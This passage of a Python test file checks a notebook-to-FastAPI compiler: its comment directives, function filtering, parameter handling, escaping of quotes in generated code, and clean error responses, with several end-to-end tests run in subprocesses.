        "# just a regular comment\ndef add(a, b):\n    return a + b\n"
    ]

    assert _extract_private_function_names(code_cells) == set()


def test_extract_private_function_names_only_marks_the_function_directly_below():

    code_cells = [
        "def add(a, b):\n    return a + b\n\n"
        "# notebook-to-api: private\n"
        "def helper(x):\n    return x\n"
    ]

    assert _extract_private_function_names(code_cells) == {"helper"}


def test_drop_private_functions_removes_the_marked_function():

    functions = [{"name": "add"}, {"name": "helper"}]
    code_cells = ["# notebook-to-api: private\ndef helper(x):\n    return x\n"]

    filtered, exclude = _drop_private_functions(functions, code_cells)

    assert [f["name"] for f in filtered] == ["add"]
    assert exclude is None


def test_drop_private_functions_with_no_directive_returns_functions_unchanged():

    functions = [{"name": "add"}]
    code_cells = ["def add(a, b):\n    return a + b\n"]

    filtered, exclude = _drop_private_functions(functions, code_cells, exclude=["add"])

    assert filtered is functions
    assert exclude == ["add"]


def test_drop_private_functions_rejects_only_naming_a_private_function():

    functions = [{"name": "add"}, {"name": "helper"}]
    code_cells = ["# notebook-to-api: private\ndef helper(x):\n    return x\n"]

    with pytest.raises(ValueError, match='"# notebook-to-api: private"'):
        _drop_private_functions(functions, code_cells, only=["helper"])


def test_drop_private_functions_treats_exclude_naming_a_private_function_as_a_no_op():
    """Naming an already-private function via `exclude` is redundant, not
    an error -- _filter_functions_by_name's own "not defined in this
    notebook" check would otherwise misfire once the function has
    already been dropped from `functions` by the time it runs.
    """

    functions = [{"name": "add"}, {"name": "helper"}]
    code_cells = ["# notebook-to-api: private\ndef helper(x):\n    return x\n"]

    filtered, exclude = _drop_private_functions(
        functions, code_cells, exclude=["helper"]
    )

    assert [f["name"] for f in filtered] == ["add"]
    assert exclude == []

    # The adjusted exclude must still compose cleanly with
    # _filter_functions_by_name -- no "not defined" error for a name
    # that's already gone.
    assert _filter_functions_by_name(filtered, only=None, exclude=exclude) == filtered


def test_extract_background_overrides_matches_a_background_directive():

    code_cells = [
        "# notebook-to-api: background\ndef regenerate_token():\n    return 1\n"
    ]

    assert _extract_background_overrides(code_cells) == {"regenerate_token": True}


def test_extract_background_overrides_matches_a_sync_directive():

    code_cells = [
        "# notebook-to-api: sync\ndef run_batch_inference():\n    return 1\n"
    ]

    assert _extract_background_overrides(code_cells) == {
        "run_batch_inference": False
    }


def test_extract_background_overrides_tolerates_a_directive_stacked_above_it():
    """Same silent-failure as private's own equivalent test above, for
    "background"/"sync" stacked with another directive.
    """

    code_cells = [
        "# notebook-to-api: background\n# notebook-to-api: tag Training\n"
        "def train_model(x):\n    return x\n"
    ]

    assert _extract_background_overrides(code_cells) == {"train_model": True}


def test_extract_background_overrides_tolerates_blank_lines_between_directive_and_def():

    code_cells = [
        "# notebook-to-api: background\n\n\ndef helper():\n    return 1\n"
    ]

    assert _extract_background_overrides(code_cells) == {"helper": True}


def test_extract_background_overrides_matches_an_async_def():

    code_cells = [
        "# notebook-to-api: sync\nasync def helper():\n    return 1\n"
    ]

    assert _extract_background_overrides(code_cells) == {"helper": False}


def test_extract_background_overrides_ignores_a_directive_with_no_following_def():

    code_cells = ["# notebook-to-api: background\nx = 1\n"]

    assert _extract_background_overrides(code_cells) == {}


def test_extract_background_overrides_ignores_an_unrelated_comment():

    code_cells = ["# just a regular comment\ndef add(a, b):\n    return a + b\n"]

    assert _extract_background_overrides(code_cells) == {}


def test_extract_background_overrides_collects_multiple_functions_across_cells():

    code_cells = [
        "# notebook-to-api: background\ndef regenerate_token():\n    return 1\n",
        "# notebook-to-api: sync\ndef run_batch_inference():\n    return 1\n",
    ]

    assert _extract_background_overrides(code_cells) == {
        "regenerate_token": True, "run_batch_inference": False,
    }


def test_extract_background_overrides_rejects_conflicting_directives_for_the_same_name():

    code_cells = [
        "# notebook-to-api: background\ndef helper():\n    return 1\n",
        "# notebook-to-api: sync\ndef helper():\n    return 1\n",
    ]

    with pytest.raises(ValueError, match="Conflicting"):
        _extract_background_overrides(code_cells)


def test_extract_background_overrides_tolerates_the_same_directive_repeated():
    """Not a conflict -- the identical directive for the same name, e.g.
    across two cells that both redefine the same function, agrees with
    itself.
    """

    code_cells = [
        "# notebook-to-api: background\ndef helper():\n    return 1\n",
        "# notebook-to-api: background\ndef helper():\n    return 2\n",
    ]

    assert _extract_background_overrides(code_cells) == {"helper": True}


def test_extract_deprecated_functions_matches_a_bare_directive():

    code_cells = [
        "# notebook-to-api: deprecated\ndef old_helper():\n    return 1\n"
    ]

    assert _extract_deprecated_functions(code_cells) == {"old_helper": None}


def test_extract_deprecated_functions_matches_a_directive_with_a_reason():

    code_cells = [
        "# notebook-to-api: deprecated: use old_helper_v2 instead\n"
        "def old_helper():\n    return 1\n"
    ]

    assert _extract_deprecated_functions(code_cells) == {
        "old_helper": "use old_helper_v2 instead"
    }


def test_extract_deprecated_functions_tolerates_blank_lines_between_directive_and_def():

    code_cells = [
        "# notebook-to-api: deprecated\n\n\ndef helper():\n    return 1\n"
    ]

    assert _extract_deprecated_functions(code_cells) == {"helper": None}


def test_extract_deprecated_functions_tolerates_a_directive_stacked_above_it():
    """Same silent-failure as private's own equivalent test above, for
    "deprecated" stacked with another directive.
    """

    code_cells = [
        "# notebook-to-api: deprecated: use v2\n# notebook-to-api: tag Legacy\n"
        "def old_fn():\n    return 1\n"
    ]

    assert _extract_deprecated_functions(code_cells) == {"old_fn": "use v2"}


def test_extract_deprecated_functions_matches_an_async_def():

    code_cells = [
        "# notebook-to-api: deprecated: slow now\nasync def helper():\n    return 1\n"
    ]

    assert _extract_deprecated_functions(code_cells) == {"helper": "slow now"}


def test_extract_deprecated_functions_ignores_a_directive_with_no_following_def():

    code_cells = ["# notebook-to-api: deprecated\nx = 1\n"]

    assert _extract_deprecated_functions(code_cells) == {}


def test_extract_deprecated_functions_ignores_an_unrelated_comment():

    code_cells = ["# just a regular comment\ndef add(a, b):\n    return a + b\n"]

    assert _extract_deprecated_functions(code_cells) == {}


def test_extract_deprecated_functions_collects_multiple_functions_across_cells():

    code_cells = [
        "# notebook-to-api: deprecated\ndef old_a():\n    return 1\n",
        "# notebook-to-api: deprecated: use new_b\ndef old_b():\n    return 1\n",
    ]

    assert _extract_deprecated_functions(code_cells) == {
        "old_a": None, "old_b": "use new_b",
    }


def test_extract_deprecated_functions_last_directive_wins_for_a_repeated_function():
    """Not a conflict, unlike a genuine background/sync mismatch -- the
    same "cell re-run with a tweaked reason" scenario
    test_extract_background_overrides_tolerates_the_same_directive_repeated
    covers for its own directive, just with the later reason winning
    instead of erroring, since there's no contradictory *other* value a
    deprecation reason could conflict with.
    """

    code_cells = [
        "# notebook-to-api: deprecated: first reason\ndef helper():\n    return 1\n",
        "# notebook-to-api: deprecated: second reason\ndef helper():\n    return 2\n",
    ]

    assert _extract_deprecated_functions(code_cells) == {"helper": "second reason"}


def test_compile_notebook_with_only_generates_an_endpoint_for_just_that_function(
    tmp_path
):
    """The generated app.py must expose exactly the requested function as
    an endpoint -- and no others -- while the excluded function must still
    be present and callable in the runtime module, since a compiled-out
    function may still be called internally by one that *is* exposed.
    """

    notebook_path = _add_and_subtract_notebook(tmp_path)
    output_dir = tmp_path / "generated"

    compile_notebook(str(notebook_path), str(output_dir), only=["add"])

    generated_app = (output_dir / "app.py").read_text(encoding="utf-8")
    runtime_module = (
        output_dir / "runtime" / "notebook_module.py"
    ).read_text(encoding="utf-8")

    assert '"/add"' in generated_app
    assert '"/subtract"' not in generated_app
    assert "def add(" in runtime_module
    assert "def subtract(" in runtime_module


def test_compile_notebook_with_exclude_omits_just_that_functions_endpoint(
    tmp_path
):

    notebook_path = _add_and_subtract_notebook(tmp_path)
    output_dir = tmp_path / "generated"

    compile_notebook(str(notebook_path), str(output_dir), exclude=["subtract"])

    generated_app = (output_dir / "app.py").read_text(encoding="utf-8")

    assert '"/add"' in generated_app
    assert '"/subtract"' not in generated_app


def test_compile_notebook_with_neither_only_nor_exclude_compiles_every_function(
    tmp_path
):
    """Preserves the previous, still-default behavior -- every top-level
    function becomes an endpoint when --only/--exclude aren't given.
    """

    notebook_path = _add_and_subtract_notebook(tmp_path)
    output_dir = tmp_path / "generated"

    compile_notebook(str(notebook_path), str(output_dir))

    generated_app = (output_dir / "app.py").read_text(encoding="utf-8")

    assert '"/add"' in generated_app
    assert '"/subtract"' in generated_app


def test_compile_notebook_never_exposes_a_private_directive_marked_function(tmp_path):
    """A function marked "# notebook-to-api: private" must never get its
    own endpoint -- but must still be present and callable in the
    runtime module, since a caller-exposed function may still call it
    internally, the same "still present, just not its own endpoint"
    contract --exclude already provides.
    """

    notebook = nbformat.v4.new_notebook()
    notebook.cells.append(
        nbformat.v4.new_code_cell(
            "# notebook-to-api: private\n"
            "def helper(x: int) -> int:\n"
            "    return x * 2\n\n"
            "def add(a: int, b: int) -> int:\n"
            "    return helper(a) + helper(b)\n"
        )
    )

    notebook_path = tmp_path / "nb.ipynb"
    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(notebook, f)

    output_dir = tmp_path / "generated"
    compile_notebook(str(notebook_path), str(output_dir))

    generated_app = (output_dir / "app.py").read_text(encoding="utf-8")
    runtime_module = (
        output_dir / "runtime" / "notebook_module.py"
    ).read_text(encoding="utf-8")

    assert '"/add"' in generated_app
    assert '"/helper"' not in generated_app
    assert "def helper(" in runtime_module


def test_compile_notebook_private_directive_still_applies_when_stacked_with_another(
    tmp_path,
):
    """The end-to-end version of
    test_extract_private_function_names_tolerates_a_directive_stacked_above_it:
    a "private" directive immediately followed by another directive (here
    "tag") on the same function must still keep it out of the compiled
    app, not silently expose it as a public endpoint.
    """

    notebook = nbformat.v4.new_notebook()
    notebook.cells.append(
        nbformat.v4.new_code_cell(
            "# notebook-to-api: private\n"
            "# notebook-to-api: tag Admin\n"
            "def helper(x: int) -> int:\n"
            "    return x * 2\n\n"
            "def add(a: int, b: int) -> int:\n"
            "    return helper(a) + helper(b)\n"
        )
    )

    notebook_path = tmp_path / "nb.ipynb"
    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(notebook, f)

    output_dir = tmp_path / "generated"
    compile_notebook(str(notebook_path), str(output_dir))

    generated_app = (output_dir / "app.py").read_text(encoding="utf-8")

    assert '"/add"' in generated_app
    assert '"/helper"' not in generated_app


def test_compile_notebook_sync_directive_overrides_a_long_running_keyword_match(
    tmp_path,
):
    """"regenerate_token" contains "generate" (a LONG_RUNNING_KEYWORDS
    match) but is genuinely fast -- "# notebook-to-api: sync" must force
    it into a real synchronous endpoint (no task_id, no BackgroundTasks),
    not the wrongly-inferred background one it would otherwise get.
    """

    notebook = nbformat.v4.new_notebook()
    notebook.cells.append(
        nbformat.v4.new_code_cell(
            "# notebook-to-api: sync\n"
            "def regenerate_token(user_id: int) -> str:\n"
            "    return str(user_id)\n"
        )
    )

    notebook_path = tmp_path / "nb.ipynb"
    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(notebook, f)

    output_dir = tmp_path / "generated"
    compile_notebook(str(notebook_path), str(output_dir))

    generated_app = (output_dir / "app.py").read_text(encoding="utf-8")
    readme = (output_dir / "README.md").read_text(encoding="utf-8")

    assert "_call_notebook_function(functools.partial(notebook_module.regenerate_token" in generated_app
    # The endpoint itself must be the plain synchronous shape -- no
    # task_id/BackgroundTasks wiring anywhere near its own definition.
    endpoint_source = generated_app.split("def regenerate_token", 1)[1]
    assert "task_id" not in endpoint_source.split("\n\n", 1)[0]
    assert "BackgroundTasks" not in endpoint_source.split("\n\n", 1)[0]
    assert "background task" not in readme.lower().split(
        "/regenerate_token"
    )[1].split("\n")[0]


def test_compile_notebook_background_directive_overrides_a_non_matching_name(
    tmp_path,
):
    """"run_batch_inference" matches none of LONG_RUNNING_KEYWORDS but is
    genuinely slow -- "# notebook-to-api: background" must force it into
    a real background/task_id endpoint, not the wrongly-inferred
    synchronous one it would otherwise get.
    """

    notebook = nbformat.v4.new_notebook()
    notebook.cells.append(
        nbformat.v4.new_code_cell(
            "# notebook-to-api: background\n"
            "def run_batch_inference(count: int) -> int:\n"
            "    return count\n"
        )
    )

    notebook_path = tmp_path / "nb.ipynb"
    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(notebook, f)

    output_dir = tmp_path / "generated"
    compile_notebook(str(notebook_path), str(output_dir))

    generated_app = (output_dir / "app.py").read_text(encoding="utf-8")
    readme = (output_dir / "README.md").read_text(encoding="utf-8")

    assert "def run_batch_inference" in generated_app
    endpoint_source = generated_app.split("def run_batch_inference", 1)[1]
    assert '"task_id": task_id, "status": "processing"' in (
        endpoint_source.split("\n\n", 1)[0]
    )
    assert "background task" in readme.lower().split(
        "/run_batch_inference"
    )[1].split("\n")[0]


def test_compile_notebook_conflicting_background_directives_is_a_clean_error(
    tmp_path,
):

    notebook = nbformat.v4.new_notebook()
    notebook.cells.append(
        nbformat.v4.new_code_cell(
            "# notebook-to-api: background\n"
            "def helper():\n"
            "    return 1\n"
        )
    )
    notebook.cells.append(
        nbformat.v4.new_code_cell(
            "# notebook-to-api: sync\n"
            "def helper():\n"
            "    return 2\n"
        )
    )

    notebook_path = tmp_path / "nb.ipynb"
    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(notebook, f)

    output_dir = tmp_path / "generated"

    with pytest.raises(ValueError, match="Conflicting"):
        compile_notebook(str(notebook_path), str(output_dir))


def test_compile_notebook_only_naming_a_private_function_is_a_clean_error(tmp_path):

    notebook = nbformat.v4.new_notebook()
    notebook.cells.append(
        nbformat.v4.new_code_cell(
            "# notebook-to-api: private\n"
            "def helper(x: int) -> int:\n"
            "    return x\n\n"
            "def add(a: int, b: int) -> int:\n"
            "    return a + b\n"
        )
    )

    notebook_path = tmp_path / "nb.ipynb"
    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(notebook, f)

    output_dir = tmp_path / "generated"

    with pytest.raises(ValueError, match='"# notebook-to-api: private"'):
        compile_notebook(str(notebook_path), str(output_dir), only=["helper"])


def test_compile_notebook_only_and_exclude_together_is_a_clean_error(tmp_path):

    notebook_path = _add_and_subtract_notebook(tmp_path)
    output_dir = tmp_path / "generated"

    with pytest.raises(ValueError, match="can't both be given"):
        compile_notebook(
            str(notebook_path), str(output_dir), only=["add"], exclude=["subtract"]
        )


def test_compiler_pipeline_generates_awaitable_endpoint_for_async_function(
    tmp_path
):
    """`async def` functions are common in notebooks that call external
    APIs (httpx/aiohttp). Compiling one must produce a valid, importable
    generated app whose endpoint actually awaits the coroutine instead of
    returning it unresolved.
    """

    notebook = nbformat.v4.new_notebook()

    notebook.cells.append(
        nbformat.v4.new_code_cell(
            "async def fetch_data(url: str) -> dict:\n"
            "    return {'url': url}\n"
        )
    )

    notebook_path = tmp_path / "async_func.ipynb"

    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(notebook, f)

    output_dir = tmp_path / "generated"

    compile_notebook(str(notebook_path), str(output_dir))

    generated_app = (output_dir / "app.py").read_text(encoding="utf-8")

    ast.parse(generated_app)

    assert "async def fetch_data(" in generated_app
    assert "functools.partial(notebook_module.fetch_data, " in generated_app


def test_compiler_pipeline_calls_keyword_only_args_by_keyword(tmp_path):
    """`def train(data, *, epochs=10)` is a common ML-notebook signature.
    Keyword-only params must be forwarded as `epochs=req.epochs`, not
    positionally, or the generated endpoint raises a TypeError on every
    call.
    """

    notebook = nbformat.v4.new_notebook()

    notebook.cells.append(
        nbformat.v4.new_code_cell(
            "def score(data: list, *, epochs: int = 10) -> dict:\n"
            "    return {'data': data, 'epochs': epochs}\n"
        )
    )

    notebook_path = tmp_path / "kwonly.ipynb"

    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(notebook, f)

    output_dir = tmp_path / "generated"

    compile_notebook(str(notebook_path), str(output_dir))

    generated_app = (output_dir / "app.py").read_text(encoding="utf-8")

    ast.parse(generated_app)

    assert "functools.partial(notebook_module.score, req.data, epochs=req.epochs)" in generated_app


def test_compiler_pipeline_positional_only_args_work_end_to_end(tmp_path):
    """Confirmed exploitable before this fix: positional-only params (those
    before a bare `/`) were dropped during extraction, so the generated
    endpoint called notebook_module.f(...) without them and every request
    raised a TypeError for missing required arguments.
    """

    notebook = nbformat.v4.new_notebook()

    notebook.cells.append(
        nbformat.v4.new_code_cell(
            "def combine(a: int, b: int, /, c: int) -> int:\n"
            "    return a + b + c\n"
        )
    )

    notebook_path = tmp_path / "posonly.ipynb"

    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(notebook, f)

    output_dir = tmp_path / "generated"

    compile_notebook(str(notebook_path), str(output_dir))

    generated_app = (output_dir / "app.py").read_text(encoding="utf-8")

    ast.parse(generated_app)

    assert "functools.partial(notebook_module.combine, req.a, req.b, req.c)" in generated_app


def test_compiler_pipeline_zero_argument_function_compiles_end_to_end(tmp_path):
    """Confirmed exploitable before this fix: a zero-parameter notebook
    function produced an empty Pydantic model class body (no fields, no
    model_config), which is a SyntaxError -- app.py failed to even
    `compile()`, breaking every endpoint in the generated API, not just
    the zero-arg one.
    """

    notebook = nbformat.v4.new_notebook()

    notebook.cells.append(
        nbformat.v4.new_code_cell(
            "def get_status() -> dict:\n"
            "    return {'ok': True}\n"
        )
    )

    notebook_path = tmp_path / "zeroarg.ipynb"

    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(notebook, f)

    output_dir = tmp_path / "generated"

    compile_notebook(str(notebook_path), str(output_dir))

    generated_app = (output_dir / "app.py").read_text(encoding="utf-8")

    ast.parse(generated_app)
    compile(generated_app, "app.py", "exec")


def test_compiler_pipeline_parameter_type_containing_a_quote_compiles_end_to_end(
    tmp_path,
):
    """Confirmed exploitable before this fix: a parameter's type
    annotation (ast.unparse'd from the notebook's own source -- e.g.
    Literal["a\\"quoted\\"value"] unparses to Literal['a"quoted"value'])
    is arbitrary, notebook-author-controlled text that can itself
    legitimately contain a double quote. That quote was embedded as a
    raw f-string inside a hand-written description="..." literal for the
    generated Pydantic Field, closing the string early and corrupting
    the rest of the line into a SyntaxError that failed to compile the
    *entire* generated app.py, not just this one parameter.
    """

    workdir = tmp_path / "workdir"
    workdir.mkdir()

    notebook_path = workdir / "nb.ipynb"
    notebook_path.write_text(
        json.dumps(
            {
                "nbformat": 4,
                "nbformat_minor": 5,
                "metadata": {},
                "cells": [
                    {
                        "cell_type": "code",
                        "execution_count": None,
                        "metadata": {},
                        "outputs": [],
                        "source": (
                            "from typing import Literal\n\n"
                            'def classify(label: Literal["a\\"quoted\\"value"]) -> str:\n'
                            "    return label\n"
                        ),
                    }
                ],
            }
        ),
        encoding="utf-8",
    )

    script = f"""
import sys

sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

from backend.compiler import compile_notebook

compile_notebook({str(notebook_path)!r}, "generated")

from generated.app import app
from fastapi.testclient import TestClient

client = TestClient(app)
headers = {{"X-API-Key": "notebook-to-api-dev-key"}}

resp = client.post("/classify", json={{"label": 'a"quoted"value'}}, headers=headers)
assert resp.status_code == 200, resp.text
assert resp.json() == {{"result": 'a"quoted"value'}}, resp.json()

schema = app.openapi()
field_description = schema["components"]["schemas"]["ClassifyRequest"]["properties"]["label"]["description"]
assert field_description == "Parameter 'label' of type Literal['a\\"quoted\\"value']", field_description

print("QUOTED_PARAMETER_TYPE_E2E_OK")
"""

    proc = subprocess.run(
        [sys.executable, "-c", script],
        cwd=str(workdir),
        capture_output=True,
        text=True,
        timeout=60,
    )

    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "QUOTED_PARAMETER_TYPE_E2E_OK" in proc.stdout


def test_compiler_pipeline_return_type_containing_a_quote_compiles_end_to_end(
    tmp_path,
):
    """Mirrors
    test_compiler_pipeline_parameter_type_containing_a_quote_compiles_end_to_end
    for a *return* type annotation, which flows into an endpoint's own
    responses={{200: {{"description": ...}}}} entry (response_description
    for a synchronous endpoint, task_response_description for a
    background one) through the exact same unescaped-embedding hazard.
    Covers both code paths in one notebook, since each builds this
    description differently.
    """

    notebook = nbformat.v4.new_notebook()

    notebook.cells.append(
        nbformat.v4.new_code_cell(
            "from typing import Literal\n\n"
            "def classify_sync(x: int) -> "
            'Literal["a\\"quoted\\"value"]:\n'
            '    return "a\\"quoted\\"value"\n\n'
            "def process_classify(x: int) -> "
            'Literal["a\\"quoted\\"value"]:\n'
            '    return "a\\"quoted\\"value"\n'
        )
    )

    notebook_path = tmp_path / "quoted_return_type.ipynb"

    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(notebook, f)

    output_dir = tmp_path / "generated"

    compile_notebook(str(notebook_path), str(output_dir))

    generated_app = (output_dir / "app.py").read_text(encoding="utf-8")

    ast.parse(generated_app)
    compile(generated_app, "app.py", "exec")


def test_compiler_pipeline_function_docstring_becomes_the_endpoint_description(
    tmp_path,
):
    """Before this fix, extract_functions_from_code (parser/ast_parser.py)
    never even extracted a function's own docstring, so it was always
    discarded no matter what a notebook author wrote -- every endpoint's
    OpenAPI description was the same generic templated sentence
    ("Auto-generated endpoint for <name>. Operation ID: <name>.
    Parameters: <names>."), regardless of how much real documentation the
    author had already written directly on the function.
    """

    workdir = tmp_path / "workdir"
    workdir.mkdir()

    notebook_path = workdir / "nb.ipynb"
    notebook_path.write_text(
        json.dumps(
            {
                "nbformat": 4,
                "nbformat_minor": 5,
                "metadata": {},
                "cells": [
                    {
                        "cell_type": "code",
                        "execution_count": None,
                        "metadata": {},
                        "outputs": [],
                        "source": (
                            "def add(a: int, b: int) -> int:\n"
                            '    """Add two numbers and return their sum."""\n'
                            "    return a + b\n"
                        ),
                    }
                ],
            }
        ),
        encoding="utf-8",
    )

    script = f"""
import sys

sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

from backend.compiler import compile_notebook

compile_notebook({str(notebook_path)!r}, "generated")

from generated.app import app

schema = app.openapi()
description = schema["paths"]["/add"]["post"]["description"]
assert description == "Add two numbers and return their sum.", description

print("DOCSTRING_DESCRIPTION_E2E_OK")
"""

    proc = subprocess.run(
        [sys.executable, "-c", script],
        cwd=str(workdir),
        capture_output=True,
        text=True,
        timeout=60,
    )

    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "DOCSTRING_DESCRIPTION_E2E_OK" in proc.stdout


def test_compiler_pipeline_function_without_docstring_keeps_the_auto_generated_description(
    tmp_path,
):
    """A function with no docstring must keep getting the previous
    behavior's auto-generated description -- this feature is additive,
    not a replacement for every endpoint's docs.
    """

    workdir = tmp_path / "workdir"
    workdir.mkdir()

    notebook_path = workdir / "nb.ipynb"
    notebook_path.write_text(
        json.dumps(
            {
                "nbformat": 4,
                "nbformat_minor": 5,
                "metadata": {},
                "cells": [
                    {
                        "cell_type": "code",
                        "execution_count": None,
                        "metadata": {},
                        "outputs": [],
                        "source": (
                            "def add(a: int, b: int) -> int:\n"
                            "    return a + b\n"
                        ),
                    }
                ],
            }
        ),
        encoding="utf-8",
    )

    script = f"""
import sys

sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

from backend.compiler import compile_notebook

compile_notebook({str(notebook_path)!r}, "generated")

from generated.app import app

schema = app.openapi()
description = schema["paths"]["/add"]["post"]["description"]
assert description == (
    "Auto-generated endpoint for add. Operation ID: add. "
    "Parameters: a, b."
), description

print("AUTO_DESCRIPTION_FALLBACK_E2E_OK")
"""

    proc = subprocess.run(
        [sys.executable, "-c", script],
        cwd=str(workdir),
        capture_output=True,
        text=True,
        timeout=60,
    )

    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "AUTO_DESCRIPTION_FALLBACK_E2E_OK" in proc.stdout


def test_compiler_pipeline_docstring_containing_quotes_and_newlines_compiles_end_to_end(
    tmp_path,
):
    """Mirrors
    test_compiler_pipeline_parameter_type_containing_a_quote_compiles_end_to_end
    for the same unescaped-embedding hazard, now on a function's own
    docstring: it's arbitrary, notebook-author-controlled text that can
    legitimately contain a double quote, a backslash, or span multiple
    lines. Before description was repr()'d rather than embedded as a raw
    f-string, any of those would close the description="..." literal
    early and corrupt the whole @app.post(...) call into a SyntaxError,
    failing the entire compile over a single endpoint's docs. Covers both
    the synchronous and background/task_id code paths, since each builds
    this @app.post(...) call separately.
    """

    notebook = nbformat.v4.new_notebook()

    notebook.cells.append(
        nbformat.v4.new_code_cell(
            "def classify_sync(x: int) -> str:\n"
            '    """Classify x as "high" or "low".\n\n'
            "    Uses a backslash \\\\ in this line too.\n"
            '    """\n'
            '    return "high"\n\n'
            "def process_classify(x: int) -> str:\n"
            '    """Classify x as "high" or "low" (background version)."""\n'
            '    return "high"\n'
        )
    )

    notebook_path = tmp_path / "quoted_docstring.ipynb"

    with open(notebook_path, "w", encoding="utf-8") as f:
        nbformat.write(notebook, f)

    output_dir = tmp_path / "generated"

    compile_notebook(str(notebook_path), str(output_dir))

    generated_app = (output_dir / "app.py").read_text(encoding="utf-8")

    ast.parse(generated_app)
    compile(generated_app, "app.py", "exec")


def test_compiler_pipeline_sync_endpoint_reports_a_raised_exception_as_a_clean_500(
    tmp_path,
):
    """Confirmed exploitable before this fix: a synchronous notebook
    function raising an exception (a ZeroDivisionError here, but any bug
    or a legitimately bad input Pydantic's own type validation can't
    catch -- a KeyError, a bad file path, ...) propagated straight out of
    the endpoint unhandled, crashing with a bare, detail-free "Internal
    Server Error" -- exactly the gap _run_background_task already closed
    for the background/task_id path (it reports the task "failed" with
    str(e) instead of leaving it stuck forever), but with no equivalent
    on the synchronous path at all.
    """

    workdir = tmp_path / "workdir"
    workdir.mkdir()

    notebook_path = workdir / "nb.ipynb"
    notebook_path.write_text(
        json.dumps(
            {
                "nbformat": 4,
                "nbformat_minor": 5,
                "metadata": {},
                "cells": [
                    {
                        "cell_type": "code",
                        "execution_count": None,
                        "metadata": {},
                        "outputs": [],
                        "source": (
                            "def divide(a: int, b: int) -> float:\n"
                            "    return a / b\n"
                        ),
                    }
                ],
            }
        ),
        encoding="utf-8",
    )

    script = f"""
import sys

sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

from backend.compiler import compile_notebook

compile_notebook({str(notebook_path)!r}, "generated")

from generated.app import app
from fastapi.testclient import TestClient

# raise_server_exceptions=False so this behaves like a real deployment
# (Starlette's ServerErrorMiddleware catching the unhandled exception)
# instead of TestClient re-raising it into this test process.
client = TestClient(app, raise_server_exceptions=False)
headers = {{"X-API-Key": "notebook-to-api-dev-key"}}

resp = client.post("/divide", json={{"a": 5, "b": 0}}, headers=headers)
assert resp.status_code == 500, resp.text
assert "divide" in resp.text
assert "ZeroDivisionError" in resp.text

print("SYNC_RAISED_EXCEPTION_E2E_OK")
"""

    proc = subprocess.run(
        [sys.executable, "-c", script],
        cwd=str(workdir),
        capture_output=True,
        text=True,
        timeout=60,
    )

    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "SYNC_RAISED_EXCEPTION_E2E_OK" in proc.stdout


def test_compiler_pipeline_sync_endpoint_lets_a_deliberate_httpexception_through_unwrapped(
    tmp_path,
):
    """A notebook function that imports fastapi itself and deliberately
    raises an HTTPException (e.g. to signal its own 404/403/409) is
    choosing that status code and message on purpose -- it must reach the
    caller as-is, not get swallowed into a generic 500 by the same
    except-Exception block that now catches everything else.
    """

    workdir = tmp_path / "workdir"
    workdir.mkdir()

    notebook_path = workdir / "nb.ipynb"
    notebook_path.write_text(
        json.dumps(
            {
                "nbformat": 4,
                "nbformat_minor": 5,
                "metadata": {},
                "cells": [
                    {
                        "cell_type": "code",
                        "execution_count": None,
                        "metadata": {},
                        "outputs": [],
                        "source": (
                            "from fastapi import HTTPException\n\n"
                            "def lookup(item_id: int) -> int:\n"
                            "    raise HTTPException(status_code=404, detail='item not found')\n"
                        ),
                    }
                ],
            }
        ),
        encoding="utf-8",
    )

    script = f"""
import sys

sys.path.insert(0, {str(PROJECT_ROOT)!r})
sys.path.insert(0, {str(workdir)!r})

from backend.compiler import compile_notebook

compile_notebook({str(notebook_path)!r}, "generated")

from generated.app import app
from fastapi.testclient import TestClient

client = TestClient(app)
headers = {{"X-API-Key": "notebook-to-api-dev-key"}}

resp = client.post("/lookup", json={{"item_id": 1}}, headers=headers)
assert resp.status_code == 404, resp.text
assert resp.json() == {{"detail": "item not found"}}, resp.json()

print("SYNC_DELIBERATE_HTTPEXCEPTION_E2E_OK")
"""

    proc = subprocess.run(
        [sys.executable, "-c", script],
        cwd=str(workdir),
        capture_output=True,
        text=True,
        timeout=60,
    )

    assert proc.returncode == 0, proc.stdout + proc.stderr
    assert "SYNC_DELIBERATE_HTTPEXCEPTION_E2E_OK" in proc.stdout


def test_compiler_pipeline_sync_endpoint_with_unserializable_result_returns_a_clean_500(
    tmp_path,
):
    """Mirrors
    test_compiler_pipeline_background_task_with_unserializable_result_is_reported_as_failed
    for a synchronous (non-background) endpoint. Confirmed exploitable
    before this fix: a synchronous function returning something FastAPI's
    response serialization can't encode (e.g. a complex number -- Python
    builtin, no extra dependency needed to demonstrate this; a raw numpy
    array or pandas DataFrame is the more common real-world case for
    "compute_stats" but requires numpy as a test dependency this project
    doesn't otherwise have) crashed with an unhandled ValueError deep
    inside FastAPI's routing internals -- which a real (non-test-client)
    deployment surfaces to the caller as a bare "Internal Server Error"
    with no detail at all, unlike every other failure mode this
    generated app already reports clearly (auth, reserved names,
    oversized bodies, ...).
    """

    workdir = tmp_path / "workdir"
    workdir.mkdir()

    notebook_path = workdir / "nb.ipynb"
    notebook_path.write_text(
        json.dumps(
            {
                "nbformat": 4,
                "nbformat_minor": 5,
                "metadata": {},
                "cells": [
                    {
                        "cell_type": "code",
                        "execution_count": None,
                        "metadata": {},
                        "outputs": [],
                        "source": (
                            "def compute_stats(x: int) -> object:\n"
                            "    return object()\n"
                        ),
                    }
                ],
            }
        ),
        encoding="utf-8",
    )

    script = f"""
import sys

